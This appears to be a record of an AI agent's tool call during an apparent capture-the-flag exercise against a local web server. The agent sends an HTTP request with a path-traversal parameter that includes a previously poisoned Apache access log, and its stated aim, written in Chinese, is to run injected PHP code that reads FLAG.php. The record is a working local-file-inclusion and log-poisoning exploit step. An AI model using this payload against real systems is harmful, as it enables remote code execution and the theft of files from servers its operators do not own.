# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 包含已投毒的access.log执行注入的PHP代码读取FLAG.php源码","directly_call_identifier":"include_poisoned_access_log","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"flag","method":"GET","query-params":"id=../../../../var/log/apache2/access.log","redirect-times":0,"show-request":"no","timeout":15,"url":"http://127.0.0.1:32835/post.php"}}
```

